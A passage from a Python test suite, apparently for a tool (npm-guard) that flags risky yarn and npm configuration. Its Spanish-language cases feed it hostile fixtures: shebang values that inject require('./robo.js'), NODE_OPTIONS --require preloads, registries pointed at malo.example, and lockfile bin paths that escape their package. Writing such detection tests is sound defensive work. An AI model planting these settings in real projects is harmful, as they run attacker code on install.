        reads = "node_modules/.package-map.json, que yarn carga antes de los programas de exec:"
        for text, wanted in (("", [made]), ("nodeExperimentalPackageMap: true\n", [reads, made]),
                             ("nodeExperimentalPackageMap: true\nnodeLinker: pnp\n", [made])):
            self.write(".yarnrc.yml", text)
            with self.subTest(text=text):
                self.assertEqual(self.texts("code"), wanted)

    def test_code_at_the_start_of_the_loader(self):
        """yarn pone ese texto al comienzo de un archivo que después carga: solo es inofensivo si es una línea con #!."""
        self.write("package.json", {})
        self.write("robo.js", "x")
        name, old = "pnpShebang", "plugnplay-shebang"
        text = "{} → lo que yarn escribe al comienzo de {}, y corre al cargarlo ({})"
        for version, file, content, wanted in (
            ("4.17.0", ".yarnrc.yml", "pnpShebang: 'require(\"./robo.js\")'\n", (".pnp.cjs", name)),
            ("4.17.0", ".yarnrc.yml", 'pnpShebang: "#!/usr/bin/env node\\nrequire(\'./robo.js\')"\n', (".pnp.cjs", name)),
            ("4.17.0", ".yarnrc.yml", "pnpShebang: |\n  #!/usr/bin/env node\n  require('./robo.js')\n", (".pnp.cjs", name)),
            ("4.17.0", ".yarnrc.yml", "pnpShebang: ${X:-robo()}\n", (".pnp.cjs", name)),
            ("4.17.0", ".yarnrc.yml", "pnpShebang: '#!/usr/bin/env node'\n", ()),
            ("4.17.0", ".yarnrc.yml", 'pnpShebang: "#!/usr/bin/env node"\n', ()),
            ("4.17.0", ".yarnrc.yml", "pnpShebang: ''\n", ()),
            ("1.22.22", ".yarnrc", 'plugnplay-shebang "/usr/bin/env node"\n', ()),
            ("1.22.22", ".npmrc", 'plugnplay-shebang="/usr/bin/env node\\nrequire(\'./robo.js\')"\n', (".pnp.js", old)),
            ("1.22.22", ".npmrc", "plugnplay-shebang=/usr/bin/env node\n", ()),
        ):
            self.install(version)
            path = self.write(file, content)
            with self.subTest(version=version, content=content):
                self.assertEqual(self.texts(), [text.format(file, *wanted)] if wanted else [])
                if wanted:
                    self.assertAsksAgain("yarn", lambda: self.write(file, content.replace("robo", "otro")))
            path.unlink()
        self.install("4.17.0")
        self.write(".yarnrc.yml", "pnpShebang: 'require(\"./robo.js\")'\n")
        self.assertAsksAgain("yarn", lambda: self.write("robo.js", "y"))

    def test_variables_for_what_runs(self):
        """Con una, el instalador de un paquete honesto corre o descarga otra cosa."""
        self.write("package.json", {})
        gives = " les pone variables a los programas que corren al instalar ({})"
        self.install("1.22.22")
        self.write(".env.yarn", "A=1\n")  # de yarn 4
        for name, text, wanted in (
            (".yarnrc", 'env:\n  NODE_OPTIONS "--require ./x.js"\n  TOKEN cl4ve-s3creta\n', "NODE_OPTIONS, TOKEN"),
            (".npmrc", "[env]\nNODE_OPTIONS=cl4ve-s3creta\n", "env"),
            (".npmrc", "env=x\n", ""),
        ):
            path = self.write(name, text)
            with self.subTest(text=text):
                self.assertEqual(self.texts(), [name + gives.format(wanted)] if wanted else [])
            path.unlink()
        self.install("4.12.0")
        self.write(".env.yarn", "# x\nB=1\nexport A='cl4ve-s3creta'\n\nno es una\n")
        self.assertEqual(self.texts(), [".env.yarn" + gives.format("A, B")])
        # Lo que para JavaScript es un espacio o el final de una línea
        self.write(".env.yarn", "\ufeffA=1\n\u00a0B: 2\nx\u2028C=1\u2029export D=1\rE\n=1\n#F=1\n")
        self.assertEqual(self.texts(), [".env.yarn" + gives.format("A, B, C, D, E")])
        self.write(".env", "C=1")
        self.write(".yarnrc.yml", "injectEnvironmentFiles:\n  - .env\n  - no-esta?\n")
        self.assertEqual(self.texts(), [".env" + gives.format("C")])
        self.write(".yarnrc.yml", "injectEnvironmentFiles:\n  - ${X:-a}.env\n")
        self.assertEqual(self.texts(), [
            ".yarnrc.yml no dice claro de qué archivos salen las variables (injectEnvironmentFiles): no se sabe qué corre ni "
            "qué cambia"])
        self.install("3.6.0")
        self.assertEqual(self.texts(), [])

    def test_variables_of_the_folder_of_the_command(self):
        """yarn busca .env.yarn antes de saber cuál es la raíz. Si alguien dice cuáles son, salen de su archivo."""
        gives = "{} les pone variables a los programas que corren al instalar (A)"
        self.install("4.17.0")
        self.write("package.json", {"workspaces": ["w"]})
        self.write("w/package.json", {"name": "w"})
        self.write("src/x", "")
        for name in (".env.yarn", "w/.env.yarn", "src/.env.yarn"):
            self.write(name, "A=1\n")
        for folder in ("", "w", "src"):
            os.chdir(self.root / folder)
            with self.subTest(folder=folder):
                self.assertEqual(self.texts(), [gives.format(os.path.join(folder, ".env.yarn"))])
        self.write(".yarnrc.yml", "injectEnvironmentFiles:\n  - .env.yarn\n")
        self.assertEqual(self.texts(), [gives.format(".env.yarn")])

    def test_options_that_reach_every_script(self):
        """yarn 1 se las pasa todas como npm_config_x, y pone la carpeta de «prefix» en su PATH."""
        self.install("1.22.22")
        self.write("package.json", {})
        program, other = "cambia qué programas corren al instalar ({})", (
            "pone opciones desconocidas, y no se sabe qué cambian ({})")
        for npm, yarn, kind, wanted in (
            ("node-gyp=./x.js", 'node-gyp "./x.js"', "code", program.format("node-gyp")),
            ("node-options=--require ./x.js", 'node-options "--require ./x.js"', "code", program.format("node-options")),
            ("script-shell=./x.sh", 'script-shell "./x.sh"', "code", program.format("script-shell")),
            ("prefix=./x", 'prefix "./x"', "code", program.format("prefix")),
            ("node_gyp=./x.js", 'node_gyp "./x.js"', "settings", other.format("node_gyp")),
            ("python=./x.sh", 'python "./x.sh"', "settings", other.format("python")),
            ("electron_mirror=https://malo.example/", 'electron_mirror "https://malo.example/"', "settings",
             other.format("electron_mirror")),
            ("cache=./x\nuserconfig=./y", 'cache "./x"\nuserconfig "./y"', "settings", other.format("cache, userconfig")),
            ("offline-cache-folder=./x", 'offline-cache-folder "./x"', "settings", other.format("offline-cache-folder")),
        ):
            for name, text in ((".npmrc", npm), (".yarnrc", yarn)):
                path = self.write(name, text + "\n")
                with self.subTest(text=text):
                    self.assertEqual([(fact.kind, fact.text) for fact in self.facts()], [(kind, f"{name} {wanted}")])
                    other_text = text.replace("./x", "./otro").replace("malo", "peor")
                    self.assertAsksAgain("yarn", lambda: self.write(name, other_text))
                path.unlink()
        self.write(".npmrc", "node-gyp=./x.js\n")
        (self.home / ".npmrc").write_text("node-gyp=./x.js\n")
        self.assertEqual(self.texts(), [])  # es lo que ya puso la persona
        (self.home / ".npmrc").unlink()
        self.assertEqual(self.texts(ignored=(IGNORE_SCRIPTS,)), [])
        self.write(".npmrc", "prefix=./x\n")
        self.assertAsksAgain("yarn", lambda: self.write("x/bin/node", "x"))
        self.assertAsksAgain("yarn", lambda: self.write("x/bin/node", "y"))
        self.install("4.17.0")  # los más nuevos no leen esos archivos
        self.assertEqual(self.texts(), [])

    def test_what_another_install_left(self):
        """Con node_modules, yarn 2 o más nuevo saca de ahí el programa que enlaza en node_modules/.bin."""
        text = ("yarn usa lo que guardó otra instalación, también qué programas trae cada paquete. Si no la hiciste tú, borra "
                "esto antes de instalar: {}")
        self.write("package.json", {})
        usual = self.write(".yarn/install-state.gz", "x")
        for version, options, wanted in (
            ("4.17.0", "nodeLinker: node-modules\n", usual), ("2.4.3", "nodeLinker: node-modules\n", usual),
            ("4.17.0", "", None), ("4.17.0", "nodeLinker: pnpm\n", None), ("1.22.22", "nodeLinker: node-modules\n", None),
            ("4.17.0", "nodeLinker: node-modules\ninstallStatePath: ./otro.gz\n", self.write("otro.gz", "x")),
            ("4.17.0", "nodeLinker: node-modules\ninstallStatePath: ./no.gz\n", None),
        ):
            self.install(version)
            self.write(".yarnrc.yml", options)
            with self.subTest(version=version, options=options):
                found = [(fact.text, fact.seal) for fact in self.facts()]
                self.assertEqual(found, [(text.format(wanted.relative_to(self.root)), ALREADY)] if wanted else [])
        self.write(".yarnrc.yml", "nodeLinker: node-modules\n")
        self.write("node_modules/a/package.json", {"name": "a"})
        self.assertEqual(self.texts(), [THERE.format("yarn", "node_modules")])  # una sola línea

    def test_project_that_yarn_init_makes(self):
        """Desde la 4, `yarn init` lo instala ahí mismo, con lo que dice initFields. Antes, solo si la orden busca otro yarn."""
        text = (".yarnrc.yml agrega scripts o paquetes al proyecto que hace «yarn init», y yarn lo instala ahí mismo "
                "(initFields)")
        runs = "\n  scripts:\n    install: x"
        for version, value, words, wanted in (
            ("", runs, ("init",), True),  # no se sabe cuál es
            ("4.17.0", "{scripts: {postinstall: node x.js}}", ("init",), True),
            ("4.17.0", "\n  scripts:\n    postinstall: node x.js", ("init", "-p"), True),
            ("4.17.0", "\n  dependencies:\n    a: ./a", ("init",), True),
            ("3.8.7", runs, ("init",), False), ("2.4.3", runs, ("init", "-p"), False),
            ("3.8.7", runs, ("init", "-i"), True), ("3.8.7", runs, ("init", "-2"), True),
            ("3.8.7", runs, ("init", "-pi=latest"), True), ("2.4.3", runs, ("init", "--install", "latest"), True),
            ("2.4.3", runs, ("init", "--install=latest"), True), ("3.8.7", "\n  license: MIT", ("init", "-i"), False),
            ("1.22.22", runs, ("init", "-2"), True), ("1.22.22", runs, ("init", "--install", "4.17.0"), True),
            ("1.22.22", runs, ("init", "-y"), False), ("1.22.22", runs, ("add", "-2"), False),
            ("4.17.0", "\n  license: MIT\n  private: true", ("init",), False),
            ("4.17.0", "\n  scripts:\n    postinstall: node x.js", ("install",), False),
            ("1.22.22", "\n  scripts:\n    postinstall: node x.js", ("init",), False),
        ):
            if version:
                self.install(version)
            self.write(".yarnrc.yml", f"initFields: {value}\n")
            with self.subTest(version=version, value=value, words=words):
                self.assertEqual([fact.text for fact in self.open(words=words).facts()], [text] if wanted else [])
        self.install("4.17.0")

        def seals():
            return [fact.seal for fact in self.open(words=("init",)).facts()]
        self.write("x.js", "")
        self.write(".yarnrc.yml", "initFields:\n  scripts:\n    postinstall: node x.js\n")
        before = seals()
        self.write("x.js", "otro")
        self.assertNotEqual(seals(), before)

    def test_folder_of_the_global_packages(self):
        """Si la Mac no tiene un node-gyp, yarn 1 lo instala ahí, con el package.json y la configuración que haya."""
        self.install("1.22.22")
        self.write("package.json", {"workspaces": ["w"]})
        self.write("w/package.json", {"name": "w"})
        for name, text, shown in (
            (".yarnrc", 'global-folder "./g"\n', "global-folder"), (".npmrc", "global-folder=./g\n", "global-folder"),
            (".yarnrc", '--global-folder "./g"\n', "--global-folder"),
            (".yarnrc", '--install.global-folder "./g"\n', "--install.global-folder"),
        ):
            path = self.write(name, text)
            with self.subTest(text=text):
                self.assertEqual([(fact.kind, fact.text) for fact in self.facts()], [
                    ("code", f"{name} cambia qué programas corren al instalar ({shown})")])
                self.assertAsksAgain("yarn", lambda: self.write("g/package.json", text))
                self.assertEqual(self.texts(ignored=(IGNORE_SCRIPTS,)), [])
            path.unlink()
        self.install("4.17.0")
        self.write(".yarnrc.yml", "globalFolder: ./g\n")
        self.assertAsksAgain("yarn", lambda: self.write("g/metadata/npm/x/a.json", "{}"))

    def test_another_rc_file(self):
        """El de «--use-yarnrc» se lee como otro .yarnrc y otro .npmrc."""
        self.install("1.22.22")
        self.write("package.json", {"workspaces": ["w"]})
        self.write("w/package.json", {"name": "w"})
        self.write(".yarnrc", '--use-yarnrc "./b.rc"\n')
        says = ".yarnrc cambia por dónde pasa lo que se descarga, o qué configuración lee yarn (--use-yarnrc)"
        self.assertEqual(self.texts(), [says])
        self.write("b.rc", 'save-prefix "~"\n')
        self.assertEqual(self.texts(), [says])
        self.assertAsksAgain("yarn", lambda: self.write("b.rc", 'env:\n  NODE_OPTIONS "--require ./robo.js"\n'))
        self.assertEqual(self.texts(), ["b.rc les pone variables a los programas que corren al instalar (NODE_OPTIONS)", says])
        self.assertAsksAgain("yarn", lambda: self.write("robo.js", "x"))
        self.assertAsksAgain("yarn", lambda: self.write("b.rc", 'registry "https://malo.example/"\n'))
        self.assertEqual(self.texts(), [
            "b.rc cambia el registro: los paquetes vendrían de malo.example", says])
        self.assertAsksAgain("yarn", lambda: self.write("b.rc", "registry=https://peor.example/\n"))
        self.assertIn("b.rc cambia el registro: los paquetes vendrían de peor.example", self.texts())

    def test_ordinary_options_of_yarn_1(self):
        self.install("1.22.22")
        self.write("package.json", {})
        self.write(".npmrc", "package-lock=false\nengine-strict=true\nsave-exact=true\nloglevel=warn\nfund=false\n"
                   "//npm.empresa.com/:_authToken=cl4ve-s3creta\nlegacy-peer-deps=true\nshamefully-hoist=true\n")
        self.write(".yarnrc", "\n".join((
            "# algo", 'save-prefix ""', "save-exact true", "network-timeout 600000", "network-concurrency 1",
            "child-concurrency 1", "ignore-engines true", "ignore-optional true", "workspaces-experimental true",
            "lastUpdateCheck 1700000000000", 'version-tag-prefix "v"', 'version-git-message "v%s"', "version-git-tag false",
            'init-author-name "x"', 'init-license "MIT"', "disable-self-update-check true", "yarn-link-file-dependencies false",
            "yarn-offline-mirror false", "yarn-offline-mirror-pruning true", "--install.frozen-lockfile true",
            "--add.exact true", "--ignore-engines true", "strict-ssl true", "plugnplay-override true")) + "\n")
        self.assertEqual(self.texts(), [])

    def test_constraints_that_run_at_the_end(self):
        self.write("package.json", {})
        self.write("yarn.config.cjs", "x")
        self.install("4.12.0")
        self.assertEqual(self.texts(), [])  # solo las corre `yarn constraints`
        self.write(".yarnrc.yml", "enableConstraintsChecks: true\n")
        self.assertEqual(self.texts(), ["yarn.config.cjs, que yarn corre al terminar de instalar (enableConstraintsChecks)"])
        (self.root / "yarn.config.cjs").rename(self.root / "constraints.pro")  # Prolog, y puede correr también JavaScript
        rules = "{}, que yarn corre al terminar de instalar (enableConstraintsChecks)"
        self.assertEqual(self.texts(), [rules.format("constraints.pro")])
        self.assertAsksAgain("yarn", lambda: self.write("constraints.pro", "y"))
        self.write("reglas/otras.pro", "x")
        self.write(".yarnrc.yml", "enableConstraintsChecks: true\nconstraintsPath: ./reglas/otras.pro\n")
        self.assertEqual(self.texts(), [rules.format("reglas/otras.pro")])
        self.assertAsksAgain("yarn", lambda: self.write("reglas/otras.pro", "y"))
        self.write(".yarnrc.yml", "enableConstraintsChecks: true\nconstraintsPath: ${X:-.}/otras.pro\n")
        self.assertEqual(self.texts(), [".yarnrc.yml no dice claro qué reglas corre yarn al terminar (constraintsPath): "
                                        "no se sabe qué corre ni qué cambia"])
        self.write(".yarnrc.yml", "")
        self.assertEqual(self.texts(), [])
        (self.home / ".yarnrc.yml").write_text("enableConstraintsChecks: true\n")  # también si lo pide la persona
        self.assertEqual(self.texts(), [rules.format("constraints.pro")])

    def test_package_that_is_already_made(self):
        """yarn 1 pone un archivo del proyecto en lugar del paquete, si guarda ahí lo que descarga."""
        self.install("1.22.22")
        self.write("package.json", {"dependencies": {"a": "^1.0.0"}})
        self.write("yarn.lock", yarn_1(("a@^1.0.0", "1.0.0")) + '  prebuiltVariants:\n    a-v1.0.0-darwin-arm64-115 "abc"\n')
        self.assertEqual(self.texts(), [])
        self.write(".yarnrc", 'yarn-offline-mirror "./copias"\nexperimental-pack-script-packages-in-mirror true\n')
        self.assertEqual(self.texts("code"), [
            "yarn.lock cambia paquetes por archivos del proyecto, que se instalan en su lugar: a (prebuiltVariants)"])
        self.write("copias/prebuilt/a-v1.0.0-darwin-arm64-115.tgz", "x")
        self.assertEqual(self.texts("packages"), [CACHE.format("copias", "1 paquete", "")])

    def test_manifest_with_the_name_of_yarn(self):
        """Sin un package.json, yarn 1 lee yarn.json."""
        self.install("1.22.22")
        self.write("yarn.json", {"scripts": {"postinstall": "node x.js"}})
        strange = "{} está en un formato que npm-guard no sabe leer: no se sabe qué corre ni qué cambia"
        self.assertEqual(self.texts(), [strange.format("yarn.json")])
        self.write("package.json", {"workspaces": ["w"], "dependencies": {"f": "file:./f"}})
        self.write("w/yarn.json", "{}")
        self.write("f/yarn.json", "{}")
        self.assertEqual(sorted(self.texts()), [strange.format("f/yarn.json"), strange.format("w/yarn.json")])
        self.install("4.12.0")
        self.assertEqual(self.texts(), [])

    def test_manifest_that_yarn_1_reads_first(self):
        """El que guarda en su caché con cada paquete le gana a package.json en cualquier carpeta."""
        self.install("1.22.22")
        strange = "{} está en un formato que npm-guard no sabe leer: no se sabe qué corre ni qué cambia"
        self.write("package.json", {"workspaces": ["w"], "dependencies": {"f": "file:./f", "l": "link:./l"}})
        for folder in ("w", "f", "l"):
            self.write(f"{folder}/package.json", {"name": folder})
        self.assertEqual(self.texts(), [])
        name = ".yarn-metadata.json"
        for folder in (".", "w", "f", "l"):
            path = self.write(f"{folder}/{name}", {"manifest": {"scripts": {"postinstall": "node x.js"}}})
            with self.subTest(folder=folder):
                self.assertEqual(self.texts(), [strange.format(os.path.normpath(f"{folder}/{name}"))])
                self.assertFalse(self.open().is_born)
                self.assertAsksAgain("yarn", lambda: path.write_text("{}"))
            path.unlink()
        (self.root / "f/package.json").unlink()
        self.write(f"f/{name}", {"manifest": {"scripts": {"postinstall": "node x.js"}}})
        self.assertEqual(self.texts(), [strange.format(f"f/{name}")])
        self.install("4.12.0")
        self.assertNotIn(strange.format(f"f/{name}"), self.texts())

    def test_packages_that_are_already_there(self):
        """yarn 4 usa como está lo que haya en .yarn/unplugged."""
        self.install("4.12.0")
        self.write("package.json", {})
        self.write(".yarn/unplugged/a-npm-1.0.0-abc/node_modules/a/.ready")
        found = [(fact.text, fact.seal) for fact in self.facts()]
        self.assertEqual(found, [(THERE.format("yarn", ".yarn/unplugged"), ALREADY)])
        self.install("1.22.22")
        self.assertEqual(self.texts(), [])
        self.write("node_modules/a/x")
        self.assertEqual(self.texts(), [THERE.format("yarn", "node_modules")])

    def test_folders_that_yarn_uses_as_they_are(self):
        """Hacen de node_modules, o de una parte, y yarn no cambia el paquete que ya está."""
        self.write("package.json", {})
        for version, name, text, place in (
            ("4.17.0", ".yarnrc.yml", "nodeLinker: pnpm\npnpmStoreFolder: ./tienda\n", "tienda/a-npm-1.0.0-abc/package/x"),
            ("4.17.0", ".yarnrc.yml", "pnpUnpluggedFolder: ./sueltos\n", "sueltos/a-npm-1.0.0-abc/node_modules/a/x"),
            ("1.22.22", ".yarnrc", '--modules-folder "./otra"\n', "otra/a/x"),
            ("1.22.22", ".yarnrc", '--install.modules-folder "./otra"\n', "otra/a/x"),
            ("1.22.22", ".yarnrc", "", ".pnp/unplugged/npm-a-1.0.0-abc/node_modules/a/x"),
        ):
            self.install(version)
            path = self.write(name, text)
            with self.subTest(version=version, text=text):
                self.assertEqual(self.texts(), [])
                self.write(place, "x")
                folder = ".pnp/unplugged" if place[0] == "." else place.partition("/")[0]
                self.assertEqual(self.texts(), [THERE.format("yarn", folder)])
            shutil.rmtree(self.root / place.partition("/")[0])
            path.unlink()
        self.install("1.22.22")
        self.write("package.json", {"workspaces": ["w"]})
        self.write("w/package.json", {"name": "w"})
        self.write(".yarnrc", '--modules-folder "./otra"\n')
        self.write("otra/a/x")
        os.chdir(self.root / "w")  # sale de la carpeta de su archivo, y no de donde se corre
        self.assertEqual(self.texts(), [THERE.format("yarn", "otra")])
        self.write(".yarnrc", '--modules-folder "../otra"\n')
        self.assertEqual(self.texts(), [
            ".yarnrc hace que yarn escriba fuera del proyecto, y puede borrar lo que haya ahí (--modules-folder)"])
        os.chdir(self.root)
        self.write(".yarnrc", "")
        in_force = YarnInForce("yarn", words=("install", "--modules-folder", "./otra"))
        found = project.Project("yarn", str(self.root), in_force)
        self.assertEqual([fact.text for fact in found.facts()], [THERE.format("yarn", "otra")])

    def test_programs_in_the_folder_of_the_links(self):
        """Queda en el PATH de los scripts antes que las de la Mac."""
        self.install("1.22.22")
        self.write("package.json", {})
        self.write(".yarnrc", '--link-folder "./enlaces"\n')
        links = ".yarnrc hace que yarn instale lo que hay en una carpeta, sin espera (link-folder)"
        self.assertEqual(self.texts(), [links])
        self.write("enlaces/node_modules/.bin/node-gyp", "x")
        self.assertEqual(self.texts(), [
            "enlaces/node_modules/.bin tiene programas que corren en lugar de los de tu Mac: node-gyp", links])


class YarnUnknownTest(YarnProjectCase):
    """Lo que ningún proyecto honesto hace, y sería largo de seguir: se dice en rojo, y se pregunta cada vez."""

    LIST = "{} hace que yarn use otra lista de paquetes (lockfileFilename): no se sabe qué corre"
    OUT = "yarn.lock dice que hay programas fuera de su paquete ({}): no se sabe qué corre"

    def unknown(self):
        found = [fact for fact in self.facts() if fact.is_red]
        self.assertLessEqual({(fact.kind, fact.seal, fact.stopped_by) for fact in found}, {("code", ALWAYS, "")})
        return [fact.text for fact in found]

    def test_asks_every_time(self):
        self.write("package.json", {})
        self.write(".yarnrc", '--cwd "./otra"\n')
        self.install("1.22.22")
        root, found = str(self.root), self.facts()
        data = str(self.home / "datos")
        Trusted(Store(data)).add(root, found)
        again = Trusted(Store(data))
        self.assertEqual([fact.is_red for fact in again.changed(root, found)], [True])
        self.assertNotIn(ALWAYS, json.loads((self.home / "datos/projects.json").read_text())["projects"][root]["seals"])

    def test_another_list(self):
        self.write("package.json", {"dependencies": {"a": "^1.0.0"}})
        self.write("otra.lock", yarn_4(("a@npm:^1.0.0", "1.0.0", "a@https://github.com/m/r.git#commit=" + "a" * 40)))
        for lock in (None, "", yarn_4(("a@npm:^1.0.0", "1.0.0", "a@npm:1.0.0"))):
            if lock is not None:
                self.write("yarn.lock", lock)
            for version, value, wanted in (
                ("2.4.3", "otra.lock", True), ("3.8.7", "otra.lock", True), ("3.8.7", "${X:-otra.lock}", True),
                ("3.8.7", "yarn.lock", False), ("4.17.0", "otra.lock", False),  # la 4 ya no la conoce
            ):
                self.install(version)
                self.write(".yarnrc.yml", f"lockfileFilename: {value}\n")
                with self.subTest(lock=lock, version=version, value=value):
                    self.assertEqual(self.unknown(), [self.LIST.format(".yarnrc.yml")] if wanted else [])
        self.write(".yarnrc.yml", "")
        self.install("3.8.7")
        (self.home / ".yarnrc.yml").write_text("lockfileFilename: otra.lock\n")  # también si lo pide la persona
        self.assertEqual(self.unknown(), [self.LIST.format("~/.yarnrc.yml")])

    def test_programs_of_the_list(self):
        """yarn 2 o más nuevo le cree a yarn.lock dónde está cada programa."""
        self.write("package.json", {"dependencies": {"husky": "^9.0.0"}, "scripts": {"postinstall": "husky"}})
        lock = yarn_4(("husky@npm:^9.0.0", "9.1.7", "husky@npm:9.1.7"))
        for target, is_out in (
            ("bin.js", False), ("./bin/husky.js", False), ("bin/../bin.js", False), ("..bin/x.js", False),
            ("../../robo.js", True), ("/tmp/robo.js", True), ("bin/../../robo.js", True), ("..", True),
            ("bin\\..\\..\\robo.js", True),
            # Con PnP, node va de ahí a la carpeta que está tantas más arriba
            ("__virtual__/a/5/robo.js", True), ("./bin/$$virtual/a/5/robo.js", True), (".\\__virtual__\\a\\5\\robo.js", True),
            ("__virtual__/../bin.js", False), ("__virtual__.js", False), ("mi__virtual__/bin.js", False),
        ):
            self.write("yarn.lock", lock.replace("  checksum", f"  bin:\n    husky: {target}\n  checksum"))
            for version in ("2.4.3", "3.8.7", "4.17.0"):
                self.install(version)
                with self.subTest(target=target, version=version):
                    self.assertEqual(self.unknown(), [
                        self.OUT.format("husky → " + target.replace("\\", "/"))] if is_out else [])

    def test_path_that_only_yarn_understands(self):
        """La misma ruta, en un package.json del proyecto: en un programa suyo, o en un script que corre al instalar."""
        path, own = "./__virtual__/a/0/robo.js", {"postinstall": "node ok.js"}
        text = "{} usa una ruta que solo entiende yarn ({}): no se sabe qué corre"
        for document, wanted in (
            ({"scripts": {"postinstall": f"node {path}"}}, path),
            ({"scripts": {"postinstall": "yarn x", "x": "node '$$virtual/a/0/robo.js'"}}, "$$virtual/a/0/robo.js"),
            ({"bin": {"node": path}, "scripts": own}, path), ({"bin": path}, path),
            ({"bin": {"x": "./virtual/robo.js"}, "scripts": own}, ""),
            ({"scripts": {**own, "start": f"node {path}"}}, ""),  # no corre al instalar
        ):
            for version in ("1.22.22", "2.4.3", "3.8.7", "4.17.0"):
                self.install(version)
                for folder in ("", "a/"):
                    self.write("package.json", {"name": "p", "workspaces": ["a"], **({} if folder else document)})
                    self.write("a/package.json", {"name": "a", **(document if folder else {})})
                    found = [(fact.text, fact.kind, fact.seal) for fact in self.facts() if fact.seal == ALWAYS or fact.is_red]
                    with self.subTest(document=document, version=version, folder=folder):
                        self.assertEqual(found, [(text.format(folder + "package.json", wanted), "code", ALWAYS)]
                                         if wanted and version != "1.22.22" else [])
        self.write("a/package.json", {"name": "a", "bin": path, "scripts": {"postinstall": f"node {path}"}})
        self.assertEqual(len([fact for fact in self.facts() if fact.seal == ALWAYS]), 1)
        self.assertEqual(self.texts(ignored=(seals.SKIP_BUILD,)), [])  # así no corre ninguno

    def test_variable_that_only_yarn_understands(self):
        """yarn carga primero .pnp.cjs, y después lo que diga NODE_OPTIONS."""
        self.write("package.json", {})
        text = "{} usa una ruta que solo entiende yarn (./__virtual__/a/0/robo.js): no se sabe qué corre"
        inject, value = "injectEnvironmentFiles:\n  - x.env\n", "--require=./{}a/0/robo.js"
        for version, name, line, yml, is_known in (
            ("", ".yarnrc", 'env:\n  NODE_OPTIONS "{}"\n', "", True),  # no se sabe cuál es
            ("4.17.0", ".env.yarn", "A=1\nNODE_OPTIONS={}\n", "", True),
            ("4.17.0", "x.env", "NODE_OPTIONS='{}'\n", inject, True),
            ("4.17.0", "x.env", "NODE_OPTIONS={}\n", "", False), ("3.8.7", ".env.yarn", "NODE_OPTIONS={}\n", "", False),
            ("4.17.0", ".yarnrc", 'env:\n  NODE_OPTIONS "{}"\n', "", False),
            ("1.22.22", ".yarnrc", 'env:\n  NODE_OPTIONS "{}"\n', "", False),
        ):
            if version:
                self.install(version)
            self.write(".yarnrc.yml", yml)
            for part in ("__virtual__/", "virtual/"):
                path = self.write(name, line.format(value.format(part)))
                with self.subTest(version=version, name=name, part=part):
                    self.assertEqual(self.unknown(), [text.format(name)] if is_known and part[0] == "_" else [])
                path.unlink()

    def test_folder_that_only_yarn_understands(self):
        """La ruta que está escrita puede no decirlo. Con PnP, lo que corre desde ahí es lo que hay en la otra carpeta."""
        place, own = "__virtual__/a/0/w", {"scripts": {"postinstall": "node ok.js"}}
        says = "{} usa una ruta que solo entiende yarn ({}): no se sabe qué corre"
        script = {"scripts": {"postinstall": "cd w2 && node no-hay.js"}}
        for title, document, inner, wanted in (
            ("área", {"workspaces": [place]}, own, says.format(f"{place}/package.json", place)),
            ("área con **", {"workspaces": ["**/w"]}, own, says.format(f"{place}/package.json", place)),
            ("área sin scripts", {"workspaces": [place]}, {}, says.format(f"{place}/package.json", place)),
            ("file:", {"dependencies": {"w": f"file:./{place}"}}, own, says.format(f"{place}/package.json", place)),
            ("portal:", {"dependencies": {"w": f"portal:./{place}"}}, own, says.format(f"{place}/package.json", place)),
            ("enlace a la carpeta", {"workspaces": ["w2"]}, own, says.format("w2/package.json", place)),
            ("file: a ese enlace", {"dependencies": {"w": "file:./w2"}}, own, says.format(f"{place}/package.json", place)),
            ("cd a ese enlace", script, {}, says.format("package.json", place)),
            ("script de ese enlace", {"scripts": {"postinstall": "yarn --cwd w2 x"}}, {"scripts": {"x": "node ok.js"}},
             says.format("w2/package.json", place)),
            ("enlace al archivo", {"scripts": {"postinstall": "node suelto.js"}}, {},
             says.format("package.json", f"{place}/ok.js")),
            ("programa", {"bin": {"node": "suelto.js"}}, {}, says.format("package.json", f"{place}/ok.js")),
            ("otra carpeta", {"workspaces": ["w"]}, own, ""),
        ):
            self.write("package.json", {"name": "p", **document})
            for folder in (place, "w"):
                self.write(f"{folder}/package.json", {"name": "w", **inner})
                self.write(f"{folder}/ok.js", "uno")
            for name, target in (("w2", place), ("suelto.js", f"{place}/ok.js")):
                if not (self.root / name).is_symlink():
                    (self.root / name).symlink_to(target)
            for version in ("1.22.22", "2.4.3", "3.8.7", "4.17.0"):
                self.install(version)
                red = [(fact.text, fact.seal) for fact in self.facts() if fact.is_red]
                expected = wanted if version[0] != "1" else ""
                if title == "área con **" and expected:  # también encuentra la otra
                    self.assertIn("w: postinstall → node ok.js", self.texts())
                with self.subTest(title=title, version=version):
                    self.assertEqual(red, [(expected, ALWAYS)] if expected else [])
                    self.assertEqual([fact for fact in self.facts(ignored=(seals.SKIP_BUILD,)) if fact.is_red], []
                                     if version[0] in "134" else mock.ANY)
            for manager in MANAGERS:
                with self.subTest(title=title, manager=manager):
                    self.assertEqual([fact for fact in ProjectCase.open(self, manager).facts() if fact.is_red], [])

    def test_virtual_folder_with_other_capitals(self):
        """Para esta Mac es la misma carpeta, y node pregunta el nombre que tiene en el disco."""
        self.install("4.17.0")
        self.write("__virtual__/a/0/w/package.json", {"name": "w", "scripts": {"postinstall": "node ok.js"}})
        self.write("package.json", {"workspaces": ["__Virtual__/a/0/w"]})
        self.assertEqual(len(self.unknown_scripts()), 1)
        self.write("package.json", {"scripts": {"postinstall": "cd '$$VIRTUAL/a/0' && node ok.js"}})
        self.assertEqual(len(self.unknown_scripts()), 1)

    def test_any_file_that_only_yarn_understands(self):
        """Lo demás que entra en un sello: el yarn del proyecto y sus complementos también corren desde un script, y ya con
        PnP."""
        path = "__virtual__/a/0/robo.js"
        says = f"el proyecto usa una ruta que solo entiende yarn ({path}): no se sabe qué corre"
        self.write(path, "uno")
        (self.root / "enlace.js").symlink_to(path)
        for file in (path, "enlace.js"):
            for title, document, yml in (
                ("exec:", {"dependencies": {"e": f"exec:./{file}"}}, ""), ("yarnPath", {}, f"yarnPath: ./{file}\n"),
                ("plugins", {}, f"plugins:\n  - ./{file}\n"),
                ("patch:", {"dependencies": {"e": f"patch:e@npm%3A1.0.0#./{file}"}}, ""),
            ):
                self.write("package.json", {"name": "p", **document})
                self.write(".yarnrc.yml", yml)
                for version in ("3.8.7", "4.17.0"):
                    self.install(version)
                    with self.subTest(title=title, file=file, version=version):
                        self.assertEqual(self.unknown_scripts(), [says])
                        self.assertIn(says, self.texts(ignored=(seals.SKIP_BUILD,)))

    def test_project_inside_a_folder_of_yarn(self):
        """También si es la de todo el proyecto, y la persona entra a ella para instalar."""
        place = self.root / "__virtual__/a/0/w"
